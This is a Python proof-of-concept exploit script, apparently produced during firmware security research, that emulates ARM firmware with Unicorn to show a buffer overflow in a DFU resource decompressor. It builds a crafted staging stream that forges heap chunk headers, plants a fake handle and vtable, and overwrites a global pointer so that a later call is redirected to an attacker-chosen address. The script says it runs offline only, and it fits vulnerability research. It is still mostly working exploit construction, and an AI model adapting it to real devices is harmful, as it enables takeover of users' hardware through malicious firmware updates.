#!/usr/bin/env python3
"""Offline proof: hijack through the resource-handle pointer in `.bss`.

Full boot emulation (`boot_heap.py`) showed that the DFU worker stack sits
*below* the decompressor buffer, so the forward overflow cannot reach a saved
`lr`.  This script proves the next candidate: overwrite the resource-partition
handle stored at `*0x2007ad60`, which `0x545b8` reloads *after* the
decompressor returns, and whose vtable is dispatched by `0xe7ad6`.

Staging stream (two blocks, so `total == file length`):

    0x0000  real resource block 0 (store, 0x1009 bytes)
    0x1009  overflow block header  flags=0x4f, len=L, out=0x1000
    0x1012  real resource block 1 compressed payload (0xecd bytes)
            ... padding, then at block-relative offsets:
            +0x1400  out chunk header, kept allocated
            +0x2408  tail free chunk header, kept consistent
            +0x3000  fake handle, +0x3100 fake vtable
            +0x61e0  u32 0x2001c000   overwrites *0x2007ad60
    0x1009+L  end of stream

The first block restores resource sector 0 and advances the output offset to
0x1000; the second block is a *compressed* block, so the decompressor ignores
its declared length and stops after 0x1000 output bytes while the read
overflows.  A store block cannot be used for the overflow: its length must
equal `uncompressed + 9`.

After the decompressor's (mocked) partition-8 write, `0x54d40` frees its
buffers, returns 1, and `0x545b8` reloads `*0x2007ad60` -- now the fake
handle -- and calls `0x526c8 -> 0xe7ad6 -> vtable[0xc]`.  The proof succeeds
when control reaches the trap page with the fake handle in `r0`.

Nothing here talks to the band.  Run `boot_heap.py ... boot_sram.bin` first.

Usage:
    python3 poc_bss.py payload_patched.bin boot_sram.bin [res_head.bin]
"""

from __future__ import annotations

import struct
import sys

from unicorn import (
    UC_ARCH_ARM,
    UC_HOOK_CODE,
    UC_MODE_THUMB,
    Uc,
    UcError,
)
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_R4,
    UC_ARM_REG_SP,
)

FLASH_SIZE = 0x0024_0000
SRAM_BASE = 0x2000_0000
SRAM_SIZE = 0x0008_0000
CTRL = 0x2000_401C
MALLOC = 0x0DF14C
FREE = 0x0DF258
FINISH = 0x0005_45B8
READ_TRAMPOLINE = 0x000E_7ABC
ERASE_TRAMPOLINE = 0x000E_7AF0
PROGRAM = 0x000E_7D7E
TRAP = 0x0FF0_0000
FAKE_TARGET = TRAP | 1

# D5 frees the two 0x2000-byte data buffers before queuing validation, so
# D6's 0x1400 decompressor buffer is the first fit at the freed buffer.
BUF = 0x2001_4F70
RES_PTR = 0x2007_AD60
SLOT_PTR = 0x2005_BC80
TOTAL_PTR = 0x2005_BC84
FAKE_OBJ = BUF + 0x3000
FAKE_VT = BUF + 0x3100
OUT_HDR = BUF + 0x1400
TAIL_HDR = BUF + 0x2408

STORE_LEN = 0x1009              # real resource block 0, header included
# Keep the read ending at 0x2007ad80, 0x20 bytes past RES_PTR.
BLOCK_LEN = 0x2007_AD80 - BUF
TAIL_SIZE = 0x2003_3968 - TAIL_HDR
FILE_LEN = STORE_LEN + BLOCK_LEN
READ_HANDLE = 0x1111
WRITE_HANDLE = 0x2222

# RTOS helpers that only block/yield or log; they do not allocate.
SKIP = {0x0DE098: 0, 0x0DDF3C: 0, 0x0DDF50: 0, 0x030BD4: 0, 0x030C5C: 0}

WINDOWS = [
    (0x1000_0000, 0x0010_0000),
    (0x3000_0000, 0x0010_0000),
    (0x3400_0000, 0x0010_0000),
    (0x3600_0000, 0x0200_0000),
    (0x3800_0000, 0x0010_0000),
    (0x4000_0000, 0x0100_0000),
    (0x5000_0000, 0x0100_0000),
    (0xE000_0000, 0x0010_0000),
]


def u32(uc, address: int) -> int:
    return struct.unpack("<I", uc.mem_read(address, 4))[0]


def build_stage(res_head: bytes) -> bytes:
    """Build the two-block staging stream from the first two resource blocks."""
    if len(res_head) < STORE_LEN + 9 + 1:
        raise SystemExit("res_head.bin is too short")
    flags0 = res_head[0]
    csz0, usz0 = struct.unpack_from("<II", res_head, 1)
    if (flags0 & 1) or csz0 != STORE_LEN or usz0 != 0x1000:
        raise SystemExit("res_head.bin does not start with a 0x1009 store block")

    off1 = STORE_LEN
    flags1 = res_head[off1]
    csz1, usz1 = struct.unpack_from("<II", res_head, off1 + 1)
    if not (flags1 & 1) or usz1 != 0x1000 or csz1 > len(res_head) - off1:
        raise SystemExit("res_head.bin has no compressed 0x1000 block next")
    payload = res_head[off1 + 9:off1 + csz1]

    stage = bytearray(FILE_LEN)
    stage[0:STORE_LEN] = res_head[0:STORE_LEN]

    # Overflow block starts at STORE_LEN; its data lands at BUF+0.
    stage[off1] = 0x4F
    struct.pack_into("<II", stage, off1 + 1, BLOCK_LEN, 0x1000)
    stage[off1 + 9:off1 + 9 + len(payload)] = payload

    # Keep the chunk after `buf` allocated, and describe the tail free chunk
    # exactly as the boot emulator found it, so free(buf)/free(out) stay sane.
    struct.pack_into("<I", stage, off1 + (OUT_HDR - BUF) + 4, 0x8000_1008)
    struct.pack_into("<II", stage, off1 + (TAIL_HDR - BUF),
                     0x2003_3968, TAIL_SIZE)
    # Fake NVMS handle and its vtable; vtable[+0xc] is the program slot.
    struct.pack_into("<I", stage, off1 + (FAKE_OBJ - BUF) + 4, FAKE_VT)
    struct.pack_into("<I", stage, off1 + (FAKE_VT - BUF) + 0x0C, FAKE_TARGET)
    # The global pointer that 0x545b8 reloads after the decompressor returns.
    struct.pack_into("<I", stage, off1 + (RES_PTR - BUF), FAKE_OBJ)
    return bytes(stage)


def main(argv: list[str]) -> int:
    payload_path = argv[1] if len(argv) > 1 else "/tmp/opencode/payload_patched.bin"
    snap_path = argv[2] if len(argv) > 2 else "/tmp/opencode/boot_sram.bin"
    res_path = argv[3] if len(argv) > 3 else "res_head.bin"
    image = open(payload_path, "rb").read()
    sram = open(snap_path, "rb").read()
    if len(sram) != SRAM_SIZE:
        raise SystemExit(f"{snap_path}: expected {SRAM_SIZE} bytes, got {len(sram)}")

    stage = build_stage(open(res_path, "rb").read())
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    uc.mem_map(0, FLASH_SIZE)
    uc.mem_write(0, image)
    uc.mem_map(SRAM_BASE, SRAM_SIZE)
    uc.mem_write(SRAM_BASE, sram)
    for base, size in WINDOWS:
        uc.mem_map(base, size)
    uc.mem_map(TRAP, 0x1000)
    uc.mem_write(TRAP, b"\x00\xbf" * 0x800)

    stack = [0x2001_0490]
    stopped = {"trap": False}

    def call(fn: int, *args: int) -> int:
        ret = TRAP | 1
        uc.reg_write(UC_ARM_REG_SP, stack[0])
        for reg, value in zip((UC_ARM_REG_R0,), args):
            uc.reg_write(reg, value)
        uc.reg_write(UC_ARM_REG_LR, ret)
        uc.emu_start(fn | 1, ret, count=20_000_000)
        stack[0] = uc.reg_read(UC_ARM_REG_SP)
        return uc.reg_read(UC_ARM_REG_R0)

    def on_code(uc, address, _size, _user):
        if address in SKIP:
            uc.reg_write(UC_ARM_REG_R0, SKIP[address])
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
            return
        if address == TRAP:
            stopped["trap"] = True
            uc.emu_stop()

    def on_read_hook(uc, _address, _size, _user):
        handle = uc.reg_read(UC_ARM_REG_R0)
        offset = uc.reg_read(UC_ARM_REG_R1)
        dest = uc.reg_read(UC_ARM_REG_R2)
        length = uc.reg_read(UC_ARM_REG_R3)
        print(f"  read off=0x{offset:x} dst=0x{dest:08x} len=0x{length:x}")
        if handle == READ_HANDLE:
            chunk = stage[offset:offset + length]
            uc.mem_write(dest, chunk + bytes(length - len(chunk)))
            uc.reg_write(UC_ARM_REG_R0, length)
        else:
            uc.reg_write(UC_ARM_REG_R0, -1)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_erase(uc, _address, _size, _user):
        # vtable[+0x10] on the mocked partition-8 handle: report success.
        uc.reg_write(UC_ARM_REG_R0, 1)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_program(uc, _address, _size, _user):
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    uc.hook_add(UC_HOOK_CODE, on_code)
    uc.hook_add(UC_HOOK_CODE, on_read_hook, begin=READ_TRAMPOLINE,
                end=READ_TRAMPOLINE)
    uc.hook_add(UC_HOOK_CODE, on_erase, begin=ERASE_TRAMPOLINE,
                end=ERASE_TRAMPOLINE)
    uc.hook_add(UC_HOOK_CODE, on_program, begin=PROGRAM, end=PROGRAM)

    # Reproduce the D2/D5 allocation sequence on the boot snapshot.  The
    # finish itself (0x54d40) allocates buf/out/state.
    session = call(MALLOC, 0x48)
    bufs = [call(MALLOC, 0x2000), call(MALLOC, 0x2000)]
    timer = call(MALLOC, 0x2C)
    # D5 frees both buffers before validation; its 0x14 context and D6's
    # 0x14 context stay live and are taken from the small chunk.
    call(FREE, bufs[0])
    call(FREE, bufs[1])
    d5ctx = call(MALLOC, 0x14)
    crc = call(MALLOC, 0x1000)
    call(FREE, crc)
    d6ctx = call(MALLOC, 0x14)
    print(f"session=0x{session:08x} buffers={[hex(x) for x in bufs]} "
          f"timer=0x{timer:08x} d5ctx=0x{d5ctx:08x} crc=0x{crc:08x} "
          f"d6ctx=0x{d6ctx:08x}")

    # D2 has already run on the band at this point in the real flow; set the
    # globals the finish reloads and the two device handles it uses.
    uc.mem_write(SLOT_PTR, struct.pack("<I", READ_HANDLE))
    uc.mem_write(TOTAL_PTR, struct.pack("<I", FILE_LEN))
    uc.mem_write(RES_PTR, struct.pack("<I", WRITE_HANDLE))

    uc.reg_write(UC_ARM_REG_SP, 0x2001_0490)
    uc.reg_write(UC_ARM_REG_LR, TRAP | 1)
    error = None
    try:
        uc.emu_start(FINISH | 1, TRAP | 1, count=80_000_000)
    except UcError as exc:  # noqa: BLE001
        error = exc
    pc = uc.reg_read(UC_ARM_REG_PC)
    r0 = uc.reg_read(UC_ARM_REG_R0)
    print(f"stop pc=0x{pc:08x} r0=0x{r0:08x}"
          + (f" ({error})" if error else ""))
    print(f"*0x{RES_PTR:08x} = 0x{u32(uc, RES_PTR):08x} "
          f"(fake 0x{FAKE_OBJ:08x})")
    print(f"fake vtable[+0xc] = 0x{u32(uc, FAKE_VT + 0xC):08x}")
    print("free list after finish:")
    p = u32(uc, CTRL)
    for _ in range(8):
        if not p:
            break
        print(f"  0x{p:08x}: next=0x{u32(uc, p):08x} "
              f"size=0x{u32(uc, p + 4):x}")
        p = u32(uc, p)
    ok = stopped["trap"] and r0 == FAKE_OBJ \
        and u32(uc, RES_PTR) == FAKE_OBJ
    print("bss hijack:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
